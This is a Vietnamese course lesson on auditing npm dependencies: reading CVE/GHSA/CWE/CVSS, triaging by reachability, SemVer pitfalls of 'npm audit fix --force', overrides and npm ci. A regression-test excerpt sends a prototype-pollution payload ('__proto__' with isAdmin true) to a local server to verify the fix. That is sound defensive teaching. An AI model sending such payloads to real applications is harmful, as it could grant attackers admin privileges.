<p><strong>Liên hệ sự cố npm ngoài đời thật và cách phòng chống:</strong> Demo <code>mini-merge</code> ở trên tái hiện đúng cơ chế của các cảnh báo Prototype Pollution nổi tiếng trên npm như <strong>lodash <code>defaultsDeep</code> — CVE-2019-10744</strong> (<code>GHSA-jf85-cpcp-j695</code>, CVSS 9.1 Critical, ảnh hưởng <code>lodash &lt; 4.17.12</code>, được vá ở <code>4.17.12</code>; về sau lodash vẫn còn advisory mới — ví dụ <code>CVE-2025-13465</code> ở <code>_.unset</code>/<code>_.omit</code>, vá ở <code>4.17.23</code> — nên hãy nâng lên bản mới nhất và chạy <code>npm audit</code> thường xuyên thay vì dừng ở một số phiên bản "được cho là an toàn") cũng như lỗ hổng trước đó <code>CVE-2018-3721</code> trong hàm <code>merge</code>/<code>defaultsDeep</code> của <code>lodash</code>. Do <code>lodash</code> nằm dưới hàng nghìn gói npm khác dưới dạng phụ thuộc bắc cầu, cảnh báo này từng lan rộng khắp cộng đồng Node.js. Cách phòng chống Prototype Pollution trong dự án thật gồm ba lớp: (1) <strong>nâng cấp gói dính lỗi</strong> (hoặc ghim phiên bản bắc cầu đã vá bằng <code>"overrides"</code>), (2) <strong>dùng object không có prototype</strong> (<code>Object.create(null)</code> hoặc <code>Map</code>) cho bảng tra cứu khoá-giá trị từ dữ liệu ngoài để không kế thừa thuộc tính trên <code>Object.prototype</code>, và (3) <strong>chặn các khoá chạm prototype</strong> (<code>__proto__</code>, <code>constructor</code>, <code>prototype</code>) kết hợp <code>Object.hasOwn()</code> trong mọi hàm gộp/sao chép đệ quy.</p>

<h3>Đọc cảnh báo bảo mật (advisory) như kỹ sư: CVE, GHSA, CWE và CVSS</h3>
<p>Khi bạn chạy <code>npm audit</code>, npm đọc cây phụ thuộc đã phân giải (bắt buộc có <code>package-lock.json</code> hoặc <code>npm-shrinkwrap.json</code>) rồi gửi danh sách tên gói và phiên bản lên endpoint audit của npm registry. Kho npm đối chiếu với <strong>GitHub Advisory Database</strong> (cơ sở dữ liệu cảnh báo bảo mật của GitHub) và trả về danh sách cảnh báo. Mỗi cảnh báo có bốn mã chuẩn bạn cần đọc hiểu ngay:</p>
<ul>
  <li><strong>CVE (Common Vulnerabilities and Exposures — mã định danh lỗ hổng công khai):</strong> Mã định danh duy nhất toàn cầu cho một lỗ hổng cụ thể, ví dụ <code>CVE-2021-44228</code>. Dùng mã này để tra trên NVD (National Vulnerability Database) hoặc nhật ký thay đổi (changelog) của thư viện.</li>
  <li><strong>GHSA (GitHub Security Advisory — mã cảnh báo bảo mật GitHub):</strong> Mã cảnh báo dạng <code>GHSA-xxxx-xxxx-xxxx</code>, là nguồn chính mà <code>npm audit</code> dẫn link tới. Đôi khi một lỗ hổng đã có GHSA trước cả khi được cấp mã CVE.</li>
  <li><strong>CWE (Common Weakness Enumeration — mã phân loại điểm yếu):</strong> Cho biết <em>loại</em> lỗ hổng là gì — ví dụ <code>CWE-79</code> (XSS), <code>CWE-1321</code> (Prototype Pollution), <code>CWE-1333</code> (ReDoS do regex chạy chậm theo cấp số mũ), hay <code>CWE-611</code> (XXE). Nhìn CWE là biết ngay cơ chế tấn công.</li>
  <li><strong>CVSS (Common Vulnerability Scoring System — thang điểm mức độ nghiêm trọng):</strong> Thang điểm từ 0.0 đến 10.0 tính theo đường tấn công (qua mạng hay phải ngồi tại máy), độ phức tạp, quyền cần có, và tác động lên tính bí mật, toàn vẹn, sẵn sàng.</li>
</ul>
<table>
<thead><tr><th>Mức độ trong npm audit</th><th>Điểm CVSS v3.1</th><th>Thường đại diện cho điều gì</th><th>Cách đội kỹ sư thường phản ứng</th></tr></thead>
<tbody>
<tr><td><strong>Critical (Nghiêm trọng tối đa)</strong></td><td>9.0 – 10.0</td><td>Thực thi mã từ xa (RCE) không cần đăng nhập, vượt qua xác thực, hoặc lộ toàn bộ dữ liệu qua mạng.</td><td>Phân loại ngay lập tức; vá và deploy khẩn nếu chạm tới production.</td></tr>
<tr><td><strong>High (Cao)</strong></td><td>7.0 – 8.9</td><td>Khai thác nghiêm trọng (stored XSS, prototype pollution, SSRF, leo thang đặc quyền) gây hậu quả lớn.</td><td>Phân loại trong ngày/sprint; chặn CI deploy nếu chạm tới production.</td></tr>
<tr><td><strong>Moderate (Trung bình)</strong></td><td>4.0 – 6.9</td><td>Cần điều kiện phụ, cần quyền sẵn, hoặc tác động giới hạn hơn.</td><td>Xếp lịch vá trong sprint bảo trì gần nhất; kiểm reachability trước.</td></tr>
<tr><td><strong>Low (Thấp)</strong></td><td>0.1 – 3.9</td><td>Khó khai thác hoặc tác động nhỏ (ví dụ DoS nhẹ với dữ liệu đầu vào ít gặp).</td><td>Ghi nhận vào backlog; gộp vào đợt cập nhật thư viện định kỳ.</td></tr>
</tbody>
</table>
<p><strong>Lưu ý quan trọng về nguồn nhãn mức độ:</strong> <code>npm</code> <em>không</em> tự tính điểm CVSS. Thay vào đó, <code>npm audit</code> hiển thị trường <code>severity</code> của từng cảnh báo lấy từ <strong>GitHub Advisory Database</strong>, và <code>cvss.score</code> chỉ là một trong các căn cứ để gắn mức độ đó (người soát advisory có thể điều chỉnh mức độ theo ngữ cảnh thực tế, và một số advisory không có điểm CVSS v3.1 đi kèm).</p>
<p>Đây là sáu lệnh <code>npm</code> bạn sẽ dùng hằng tuần khi rà dự án thật (các lệnh này gọi lên npm registry thật hoặc đọc <code>node_modules</code> thật nên không chạy trong môi trường offline của bài; khi có mạng bạn chạy trực tiếp trong thư mục dự án Node của mình):</p>
<pre><code class="language-bash"><span class="tok-comment"># 1. Quét toàn bộ (gồm cả dependencies chạy thật lẫn devDependencies)</span>
npm audit

<span class="tok-comment"># 2. Chỉ quét gói chạy production: bỏ qua devDependencies (eslint, jest, typescript...)</span>
npm audit --omit=dev

<span class="tok-comment"># 3. Chốt chặn CI: chỉ trả mã lỗi khi production có lỗ High hoặc Critical</span>
npm audit --omit=dev --audit-level=high

<span class="tok-comment"># 4. Xuất JSON để viết script lọc hoặc lưu làm báo cáo CI</span>
npm audit --omit=dev --json &gt; audit-report.json

<span class="tok-comment"># 5. Truy vết VÌ SAO một gói bắc cầu được cài (chuỗi gói cha nào kéo nó vào)</span>
npm explain mini-merge

<span class="tok-comment"># 6. Liệt kê MỌI bản sao và phiên bản của gói trong node_modules (phát hiện diamond dependency)</span>
npm ls mini-merge</code></pre>

<h3>Mức độ High/Critical có chắc chắn ảnh hưởng dự án của bạn không? (Reachability)</h3>
<p>Đây là bước chuyển tư duy lớn nhất giữa sinh viên mới làm quen và kỹ sư đi làm: <strong>điểm CVSS cao trên giấy không đồng nghĩa với việc server của bạn đang bị khai thác được.</strong></p>
<p>Quay lại hình ảnh bếp nhà hàng. Giả sử hãng nồi ra thông báo thu hồi mức CAO: <em>"Tay cầm nhựa của Nồi Súp Mẫu X sẽ chảy nếu đặt vào lò nướng công nghiệp 300°C."</em> Trước khi hoảng loạn đóng cửa quán ngay tối nay, bạn hỏi hai câu rất thực tế: (1) Nồi Mẫu X có nằm trong bếp nấu cho khách không, hay chỉ để trong phòng nghỉ nhân viên? (2) Bếp mình có bao giờ cho nồi đó vào lò 300°C không, hay chỉ đặt trên bếp lửa nhỏ?</p>
<p>Trong phần mềm, kiểm tra hai câu hỏi đó gọi là <strong>reachability analysis</strong> (phân tích khả năng chạm tới). Khi thấy cảnh báo, hãy đi qua đúng ba cổng kiểm tra:</p>
<ol>
  <li><strong>Phạm vi — production runtime hay <code>devDependencies</code>:</strong> Giả sử có một lỗi ReDoS mức High (xem <a href="/courses/web-security/learn?lessonSlug=sec-6-4-redos">Bài 6.4</a>) nằm trong một gói phụ trợ chỉ dùng bởi <code>eslint</code> hoặc <code>jest</code>. Khi build Docker production bằng <code>npm ci --omit=dev</code>, gói đó thậm chí không có mặt trong container, và kẻ tấn công ngoài internet không thể gửi HTTP request vào linter trên máy laptop của bạn. Bạn vẫn nên cập nhật gói dev trong đợt bảo trì, chứ không cần dựng cả đội dậy lúc 2 giờ sáng.</li>
  <li><strong>Đường đi code (code path reachability):</strong> Một thư viện SDK đa năng có cả hàm <code>exportCsv()</code> lẫn <code>parseXml()</code>. Nếu CVE chỉ nằm trong <code>parseXml()</code> còn toàn bộ dự án của bạn chỉ gọi <code>exportCsv()</code>, hàm lỗi hiện chưa bị chạm tới (nhưng vẫn cần ghi chú theo dõi phòng tháng sau có người gọi tới).</li>
  <li><strong>Dữ liệu đầu vào có do kẻ xấu điều khiển không:</strong> Dữ liệu từ bên ngoài (body HTTP, query string, header, tệp tải lên, webhook bên thứ ba) có thật sự đi vào hàm đó không? Lỗ XSS trong bộ dựng Markdown là Critical nếu bạn dựng bình luận của người dùng lạ, nhưng rủi ro tức thời thấp hơn nhiều nếu nó chỉ biên dịch các tệp <code>.md</code> tĩnh do chính bạn viết lúc build.</li>
</ol>

<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Đọc dữ kiện cảnh báo</span><span class="lz-d">Mở link GHSA/CVE. Xem rõ CWE, dải phiên bản dính lỗi, và có bản vá không phá vỡ tương thích hay không.</span></div>
<div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Tách prod và dev</span><span class="lz-d">Chạy <code>npm audit --omit=dev</code> và <code>npm explain &lt;gói&gt;</code>. Tách gói chạy thật khỏi công cụ lint/test/build.</span></div>
<div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Kiểm khả năng chạm tới</span><span class="lz-d">Rà xem route nào gọi tới hàm dính lỗi và dữ liệu người dùng không tin cậy có đi vào đó không.</span></div>
<div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Chọn hành động an toàn</span><span class="lz-d">Vá ngay (P0), lập PR nâng major có kế hoạch, ghim bằng <code>overrides</code>, hoặc ghi nhận ngoại lệ có hạn kèm test.</span></div>
</div>

<p>Trước khi chạy script phân loại, hãy giải mã cấu trúc chính xác của hai mục lỗ hổng trích từ báo cáo <code>npm audit --json</code> của Demo 2 (lược đồ <code>auditReportVersion: 2</code>, dùng từ npm v7 trở đi) — một gói bắc cầu có bản vá an toàn (<code>mini-merge</code>) và một gói trực tiếp đòi nâng phiên bản major (<code>mini-markdown</code>):</p>
<pre><code class="language-json">{
  "auditReportVersion": 2,
  "vulnerabilities": {
    "mini-merge": {
      "name": "mini-merge",
      "severity": "high",
      "isDirect": false,
      "via": [
        { "source": 1099001, "title": "Prototype Pollution in mini-merge", "cwe": ["CWE-1321"], "cvss": { "score": 8.1 } }
      ],
      "effects": ["mini-config-loader"],
      "fixAvailable": true
    },
    "mini-markdown": {
      "name": "mini-markdown",
      "severity": "critical",
      "isDirect": true,
      "via": [
        { "source": 1099002, "title": "Stored XSS via unsafe link scheme in mini-markdown", "cwe": ["CWE-79"], "cvss": { "score": 9.1 } }
      ],
      "effects": [],
      "fixAvailable": { "name": "mini-markdown", "version": "3.0.0", "isSemVerMajor": true }
    }
  }
}</code></pre>
<ul>
  <li><strong><code>isDirect</code> (do npm trả về):</strong> Kiểu boolean — <code>true</code> nếu gói đó được khai báo trực tiếp trong <code>package.json</code> của bạn (như <code>mini-markdown</code>), hoặc <code>false</code> nếu nó bị kéo vào dưới dạng phụ thuộc bắc cầu (như <code>mini-merge</code>).</li>
  <li><strong><code>via</code> (do npm trả về):</strong> Mảng chứa hoặc <strong>object advisory gốc</strong> (như ví dụ trên, khi chính gói này mang lỗ hổng) hoặc <strong>chuỗi tên gói trung gian</strong> (ví dụ <code>["mini-merge"]</code> ở mục của gói cha <code>mini-config-loader</code>, cho biết gói cha chỉ bị vạ lây qua gói con). Đó là lý do Demo 2 viết <code>entry.via.find((v) =&gt; typeof v === 'object')</code> để bóc đúng thông tin advisory gốc.</li>
  <li><strong><code>effects</code> (do npm trả về):</strong> Danh sách tên các gói phụ thuộc bị ảnh hưởng bởi gói dính lỗi này (ở đây <code>mini-config-loader</code> bị ảnh hưởng bởi <code>mini-merge</code>, còn gói trực tiếp <code>mini-markdown</code> có mảng rỗng <code>[]</code>).</li>
  <li><strong><code>fixAvailable</code> (do npm trả về):</strong> Có ba dạng — <code>true</code> (như <code>mini-merge</code>: có bản vá tương thích SemVer, chạy <code>npm audit fix</code> được ngay), <code>false</code> (chưa có bản vá tự động, như <code>mini-xml-helper</code> trong Demo 2), hoặc object <code>{ name, version, isSemVerMajor }</code> (như <code>mini-markdown</code>) chỉ rõ gói cần nâng và cờ <code>isSemVerMajor: true</code> cảnh báo đây là bản nâng major phá vỡ tương thích.</li>
</ul>
<p><strong>Những gì <code>npm audit --json</code> KHÔNG có sẵn:</strong> Trong Demo 2 dưới đây (<code>chay/sec-8-1-npm-audit/02-triage-audit-json.mjs</code>), các trường <code>scope</code> (<code>'prod'</code> hay <code>'dev'</code>) và <code>reachable</code> (<code>true</code> hay <code>false</code>) trong <code>projectContext</code> là <strong>dữ liệu ngữ cảnh do bài tự gán thêm</strong> — chúng không tồn tại trong output thật của <code>npm audit --json</code>. Trong dự án thật, bạn phải tự xác định <code>scope</code> (bằng <code>npm audit --omit=dev</code> hoặc đọc cờ <code>dev</code> trong <code>package-lock.json</code>) và tự kiểm tra <code>reachable</code> bằng cách soi codebase của mình.</p>
<p>Hãy chạy thử script phân loại tại <code>chay/sec-8-1-npm-audit/02-triage-audit-json.mjs</code> với một báo cáo <code>npm audit --json</code> (định dạng report version 2) gồm bốn cảnh báo điển hình: một Prototype Pollution bắc cầu ở prod, một XSS Critical trực tiếp đòi nâng MAJOR, một ReDoS High chỉ nằm ở dev, và một XXE Moderate ở prod nhưng hàm lỗi không được gọi:</p>
<pre><code class="language-javascript"><span class="tok-comment">// Trích từ chay/sec-8-1-npm-audit/02-triage-audit-json.mjs</span>
function triage(entry, ctx) {
  const advisory = entry.via.find((v) =&gt; typeof v === 'object');
  const fix = entry.fixAvailable;
  let fixMode = 'NO_FIX_YET';
  if (fix === true) fixMode = 'SAFE_PATCH (npm audit fix)';
  else if (fix &amp;&amp; fix.isSemVerMajor) fixMode = 'BREAKING_MAJOR (-&gt; ' + fix.version + ', plan PR)';

  let priority = 'P2 (Backlog / dev-only)';
  if (ctx.scope === 'prod' &amp;&amp; ctx.reachable &amp;&amp; ['critical', 'high'].includes(entry.severity)) {
    priority = 'P0 (Patch ASAP)';
  } else if (ctx.scope === 'prod') {
    priority = 'P1 (Track / mitigate)';
  }
  return { pkg: entry.name, sev: entry.severity.toUpperCase() + ' (' + advisory.cvss.score + ')', cwe: advisory.cwe[0], scope: ctx.scope, direct: entry.isDirect ? 'direct' : 'transitive via ' + entry.effects.join(','), reachable: ctx.reachable ? 'YES' : 'NO', fixMode, priority };
}</code></pre>
<div class="out">=== TRIAGE REPORT (4 advisories from npm audit --json) ===
P0 (Patch ASAP) | mini-merge | HIGH (8.1) | CWE-1321 | scope=prod | transitive via mini-config-loader
   reachable=YES | fix=SAFE_PATCH (npm audit fix)
P0 (Patch ASAP) | mini-markdown | CRITICAL (9.1) | CWE-79 | scope=prod | direct
   reachable=YES | fix=BREAKING_MAJOR (-&gt; 3.0.0, plan PR)
P2 (Backlog / dev-only) | mini-regex-lint | HIGH (7.5) | CWE-1333 | scope=dev | transitive via eslint-plugin-demo
   reachable=NO | fix=SAFE_PATCH (npm audit fix)
P1 (Track / mitigate) | mini-xml-helper | MODERATE (5.3) | CWE-611 | scope=prod | transitive via report-sdk
   reachable=NO | fix=NO_FIX_YET
SUMMARY: total=4, prod_reachable=2</div>
<p>Nhìn bảng kết quả đó, bạn không còn mơ hồ trước con số "4 lỗ hổng" nữa: chỉ có <strong>2</strong> mục thật sự chạm tới production. Gói <code>mini-merge</code> vá được ngay bằng bản patch an toàn; gói <code>mini-markdown</code> cần một PR nâng phiên bản major có đọc changelog và chạy test; còn lỗi ReDoS mức High trong <code>mini-regex-lint</code> chỉ nằm ở <code>devDependencies</code> nên không cần hotfix khẩn cấp.</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — Tắt hẳn <code>npm audit</code> vì "toàn cảnh báo giả ở gói dev".</strong> Khi lập trình viên thấy quá nhiều cảnh báo ồn ào từ <code>devDependencies</code>, phản xạ xấu hay gặp là thêm <code>audit=false</code> vào <code>.npmrc</code> hoặc lờ đi vĩnh viễn. Hiện tượng đó gọi là <em>alert fatigue</em> (mệt mỏi vì cảnh báo) — và nó đảm bảo bạn sẽ bỏ sót đúng cái lỗ hổng Critical chạy thật trong Express, Next.js hay thư viện xác thực khi nó xuất hiện. Hãy lọc nhiễu đúng cách bằng <code>npm audit --omit=dev</code> thay vì rút phích cắm chuông báo cháy.</p></div>

<h3>Cập nhật an toàn: SemVer, cái bẫy --force, overrides và npm ci</h3>
<p>Để vá mà không làm hỏng ứng dụng, bạn cần nắm vững <strong>SemVer (Semantic Versioning — phiên bản ngữ nghĩa)</strong>: mỗi phiên bản npm gồm ba số <code>MAJOR.MINOR.PATCH</code> (ví dụ <code>1.2.0</code>).</p>
<ul>
  <li><strong>PATCH (<code>1.2.0</code> -&gt; <code>1.2.1</code>):</strong> Vá lỗi và vá bảo mật, tương thích ngược hoàn toàn.</li>
  <li><strong>MINOR (<code>1.2.0</code> -&gt; <code>1.3.0</code>):</strong> Thêm tính năng mới, vẫn tương thích ngược.</li>
  <li><strong>MAJOR (<code>1.2.0</code> -&gt; <code>2.0.0</code>):</strong> <strong>Breaking change (thay đổi phá vỡ tương thích)</strong> — xoá hàm cũ, đổi tham số, hoặc đổi hành vi mặc định có thể làm sập code hiện tại.</li>
</ul>
<p>Trong <code>package.json</code>, ký hiệu đầu phiên bản quy định biên độ npm được tự động nâng: dấu <code>^1.2.0</code> (caret — dấu mũ) cho phép nâng <code>MINOR</code> và <code>PATCH</code> trong cùng major <code>1</code> (nhỏ hơn <code>2.0.0</code>; lưu ý với bản <code>0.x.y</code> thì dấu mũ chặt hơn, giữ nguyên minor); dấu <code>~1.2.0</code> (tilde — dấu ngã) chỉ cho phép nâng <code>PATCH</code> (<code>&lt;1.3.0</code>); còn ghi <code>1.2.0</code> không dấu là khoá cứng đúng bản đó.</p>
<p><strong>Nếu chạy <code>npm audit fix</code> so với <code>npm audit fix --force</code> thì sao?</strong> Lệnh <code>npm audit fix</code> thường tôn trọng quy tắc SemVer — chỉ cài các bản patch/minor tương thích ngược. Khi bản vá nằm ở phiên bản <code>MAJOR</code> mới (như <code>mini-markdown@3.0.0</code>), <code>npm audit fix</code> cố tình dừng lại để báo cho bạn biết. Nếu bạn gõ thêm <code>--force</code>, npm sẽ phá bỏ ranh giới SemVer: nhảy vọt sang phiên bản major mới (và trong một số tình huống thậm chí còn <em>hạ cấp</em> gói về một bản major rất cũ chỉ vì nhánh cũ không khớp cảnh báo!). Đó chính là cách nhiều nhóm đồ án SWP391 tự làm hỏng cả repo ngay trước ngày bảo vệ.</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — Gõ <code>npm audit fix --force</code> chỉ vì thấy terminal in câu gợi ý đó.</strong> Không bao giờ chạy <code>--force</code> bừa bãi trên nhánh dùng chung hay sát giờ nộp bài. Khi <code>fixAvailable</code> báo <code>isSemVerMajor: true</code>, hãy tách một nhánh Git riêng, đọc hướng dẫn nâng cấp (migration guide / CHANGELOG), sửa các chỗ gọi hàm đổi cú pháp, và chạy toàn bộ bộ test trước khi merge.</p></div>

<p><strong>Nếu lỗ hổng nằm ở thư viện bắc cầu mà gói cha chưa chịu ra bản mới thì sao?</strong> Từ npm 8.3 trở đi, bạn có thể dùng trường <code>"overrides"</code> trong <code>package.json</code> (bên Yarn gọi là <code>"resolutions"</code>) để ép npm cài phiên bản patch/minor đã vá của gói con:</p>
<pre><code class="language-json">{
  "dependencies": {
    "mini-config-loader": "^1.0.0"
  },
  "overrides": {
    "mini-merge": "1.2.1"
  }
}</code></pre>
<p>Giải thích nhanh 3 dòng cấu hình này: ngay cả khi <code>mini-config-loader</code> vẫn đang kéo <code>mini-merge@1.2.0</code> trong lockfile cũ, khối <code>"overrides"</code> buộc npm cài <code>1.2.1</code> trên toàn cây phụ thuộc (bạn cũng có thể giới hạn chỉ áp dụng dưới một gói cha duy nhất dạng <code>"mini-config-loader": { "mini-merge": "1.2.1" }</code>). Chỉ nên ghi đè sang bản patch/minor tương thích — ép sang bản major khác dễ làm hỏng chính gói cha — và nhớ gỡ bỏ <code>overrides</code> khi gói cha đã phát hành bản cập nhật chính thức.</p>
<p>Chạy tệp <code>chay/sec-8-1-npm-audit/03-semver-and-force-trap.mjs</code> để nhìn tận mắt kiểm tra dải SemVer, lỗi <code>TypeError</code> nổ tung khi <code>--force</code> nhảy mù từ v2 lên v3, và cách <code>overrides</code> ghim gói bắc cầu an toàn:</p>
<pre><code class="language-javascript"><span class="tok-comment">// Trích từ chay/sec-8-1-npm-audit/03-semver-and-force-trap.mjs</span>
<span class="tok-comment">// Code app viết cho mini-markdown v2 gọi render(string)</span>
const miniMarkdownV2 = { render: (text) =&gt; '&lt;p&gt;' + text + '&lt;/p&gt;' };
<span class="tok-comment">// Bản v3 đổi chữ ký sang render({ source }) -&gt; thay đổi MAJOR phá vỡ tương thích</span>
const miniMarkdownV3 = {
  render: (opts) =&gt; {
    if (typeof opts !== 'object' || !opts?.source) {
      throw new TypeError('mini-markdown v3: render() requires { source: string }');
    }
    return '&lt;p&gt;' + opts.source.replace(/javascript:/gi, '') + '&lt;/p&gt;';
  },
};
<span class="tok-comment">// Mô phỏng code app cũ chạy sau khi --force tự ý nhảy v2 -&gt; v3</span>
function renderPostWith(lib, raw) {
  return lib.render(raw);
}</code></pre>
<div class="out">=== 1. SemVer range checks ===
range=^1.2.0  candidate=1.2.1 -&gt; allowed=true
range=^1.2.0  candidate=1.9.0 -&gt; allowed=true
range=^1.2.0  candidate=2.0.0 -&gt; allowed=false
range=~1.2.0  candidate=1.2.5 -&gt; allowed=true
range=~1.2.0  candidate=1.3.0 -&gt; allowed=false
range=1.2.0   candidate=1.2.1 -&gt; allowed=false

=== 2. Simulating npm audit fix --force (MAJOR 2.4.0 -&gt; 3.0.0) ===
With v2.4.0 (old API): &lt;p&gt;Hello FPTU&lt;/p&gt;
After blind --force to v3.0.0 -&gt; CRASH: TypeError: mini-markdown v3: render() requires { source: string }

=== 3. Resolving transitive dependency with package.json overrides ===
Before override: mini-merge@1.2.0
After override:  mini-merge@1.2.1 (satisfies parent ^1.2.0 = true)</div>

<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Truy vết đường đi bằng <code>npm explain</code></div><div class="lz-nsub">Xác nhận gói lỗi là trực tiếp hay bắc cầu, prod hay dev, và có tồn tại nhiều bản sao khác nhau không.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Chọn cách vá ít rủi ro nhất</div><div class="lz-nsub">Patch/minor -&gt; <code>npm audit fix</code> hoặc cập nhật đích danh; gói bắc cầu bị kẹt -&gt; <code>overrides</code>; major -&gt; mở nhánh riêng đọc migration guide.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Chạy test hồi quy bảo mật &amp; tính năng</div><div class="lz-nsub">Chứng minh vừa chặn được payload tấn công, vừa không làm gãy tính năng bình thường của người dùng.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Commit <code>package-lock.json</code> &amp; deploy bằng <code>npm ci</code></div><div class="lz-nsub">Khoá cứng phiên bản và mã băm SHA-512 để CI và Docker cài đúng hệt cây thư viện bạn đã test.</div></div></div>
</div>

<p><strong>Kỷ luật lockfile và <code>npm ci</code>:</strong> Luôn commit <code>package-lock.json</code> vào Git. Trong Dockerfile và GitHub Actions, hãy chạy <code>npm ci --omit=dev</code> thay vì <code>npm install</code>. Vì sao? Lệnh <code>npm install</code> có thể âm thầm kéo phiên bản mới hơn theo dấu <code>^</code> khiến server chạy khác máy bạn, còn <code>npm ci</code> xoá sạch <code>node_modules</code>, cài đúng từng phiên bản ghi trong <code>package-lock.json</code>, kiểm mã băm toàn vẹn SHA-512 (<code>integrity</code>) của từng gói, và báo lỗi ngay nếu <code>package.json</code> lệch với lockfile.</p>

<div class="note-ct"><strong>Bài học từ một dự án sinh viên thật chạy production:</strong> Trên một dự án web Next.js + Express + Docker đang chạy thật, một bản vá bảo mật chưa bao giờ được coi là xong chỉ vì bạn đã sửa xong code hay nâng xong số phiên bản. Giống như mọi bản vá upload, OAuth hay thu hồi phiên của dự án thật đó đều đi kèm test tự động để chứng minh lỗi cũ đã chết và luồng bình thường vẫn xanh, mỗi lần nâng cấp thư viện vá bảo mật cũng cần kiểm lockfile và chạy test hồi quy trước khi deploy.</div>

<p>Chạy tệp <code>chay/sec-8-1-npm-audit/04-regression-test-after-patch.mjs</code> để xem cả bước kiểm tra cấu trúc <code>package-lock.json</code> (<code>lockfileVersion: 3</code> + mã băm SHA-512 <code>integrity</code> + cờ <code>dev</code>) lẫn bài test hồi quy tự động bằng <code>node:assert/strict</code> trên server cục bộ <code>127.0.0.1:18582</code>:</p>
<pre><code class="language-javascript"><span class="tok-comment">// Trích từ chay/sec-8-1-npm-audit/04-regression-test-after-patch.mjs</span>
await fetch('http://127.0.0.1:18582/api/profile/preferences', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: '{"__proto__":{"isAdmin":true}}',
});
const adminRes = await fetch('http://127.0.0.1:18582/api/admin/stats');
assert.equal(adminRes.status, 403);
console.log('PASS: Prototype pollution blocked -&gt; GET /api/admin/stats returned 403');

const prefRes = await fetch('http://127.0.0.1:18582/api/profile/preferences', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({ theme: 'dark' }),
});
const prefJson = await prefRes.json();
assert.equal(prefRes.status, 200);
assert.equal(prefJson.theme, 'dark');</code></pre>
<div class="out">=== 1. Lockfile verification (lockfileVersion 3) ===
pkg=mini-merge version=1.2.1 scope=prod status=true
pkg=mini-regex-lint version=2.1.3 scope=dev status=OMITTED_IN_PROD

=== 2. Automated regression tests on 127.0.0.1:18582 ===
PASS: Prototype pollution blocked -&gt; GET /api/admin/stats returned 403
PASS: Normal feature works -&gt; theme updated to "dark"</div>

<h3>Cách làm đúng vs. cách làm chưa đủ mà nhiều người tưởng đủ</h3>
<table>
<thead><tr><th>Cách làm CHƯA ĐỦ / hay làm nhầm</th><th>Cách làm ĐÚNG</th><th>Vì sao khác biệt</th></tr></thead>
<tbody>
<tr><td>Gõ <code>npm audit fix --force</code> thẳng trên nhánh <code>main</code></td><td>Kiểm <code>isSemVerMajor</code> trước; tách nhánh riêng nâng major kèm đọc CHANGELOG và chạy test</td><td><code>--force</code> vượt ranh giới major (hoặc hạ cấp gói), dễ làm vỡ API âm thầm lúc chạy thật</td></tr>
<tr><td>Cho CI fail ngay khi <code>npm audit</code> mặc định có bất kỳ cảnh báo nào</td><td>Chặn deploy bằng <code>npm audit --omit=dev --audit-level=high</code> và rà gói dev/mức thấp định kỳ</td><td>Chặn release vì lỗi ReDoS trong linter khiến cả nhóm tìm cách lách bỏ luôn bước kiểm bảo mật</td></tr>
<tr><td>Tắt audit (<code>audit=false</code>) để terminal hết chữ đỏ</td><td>Phân loại theo reachability và lập phiếu ghi nhận có thời hạn cho lỗi thật sự chưa chạm tới</td><td>Tắt máy quét khiến bạn mù hoàn toàn khi có lỗ hổng Critical chạy thật mới công bố</td></tr>
<tr><td>Sửa tay số phiên bản trong <code>package.json</code> rồi chạy <code>npm install</code> trong Docker</td><td>Cập nhật và commit <code>package-lock.json</code>, build ảnh production bằng <code>npm ci --omit=dev</code></td><td><code>npm install</code> trong Docker có thể kéo phiên bản chưa hề được kiểm thử</td></tr>
<tr><td>Nâng một gói cha rồi đinh ninh lỗ hổng bắc cầu đã biến mất</td><td>Kiểm lại bằng <code>npm ls &lt;gói&gt;</code> và <code>npm explain &lt;gói&gt;</code> xem còn bản sao cũ nào không</td><td>Phụ thuộc hình thoi (diamond dependency) có thể giữ lại một bản sao lỗi nằm dưới gói cha khác</td></tr>
</tbody>
</table>

<h3>Bên Spring Boot / Java thì sao?</h3>
<p>Vì bạn cũng đang học <strong>Spring Boot / Java</strong> (xem thêm khoá <a href="/courses/spring-boot">Spring Boot</a>), tin vui là toàn bộ tư duy vừa học khớp nguyên sang hệ sinh thái Java — chỉ đổi tên công cụ. Maven (<code>pom.xml</code>) và Gradle (<code>build.gradle</code>) cũng kéo cây phụ thuộc bắc cầu đồ sộ không kém npm (Log4Shell CVE-2021-44228 chính là ví dụ kinh điển).</p>
<ul>
  <li><strong>Soi cây phụ thuộc:</strong> Chạy <code>mvn dependency:tree</code> (hoặc <code>./gradlew dependencies</code>) — tương đương <code>npm explain</code> và <code>npm ls</code>.</li>
  <li><strong>Quét CVE:</strong> Dùng <strong>OWASP Dependency-Check</strong> (<code>mvn org.owasp:dependency-check-maven:check</code>), <strong>Trivy</strong> hoặc <strong>Snyk</strong> trong CI — tương đương <code>npm audit</code>.</li>
  <li><strong>Ghim phiên bản phụ thuộc bắc cầu:</strong> Trong dự án Spring Boot Maven, bạn ghi đè thuộc tính phiên bản trong <code>&lt;properties&gt;</code> (đối với thư viện thuộc Spring Boot BOM) hoặc ghim trực tiếp trong <code>&lt;dependencyManagement&gt;</code> — tương đương hệt <code>"overrides"</code> của npm.</li>
</ul>
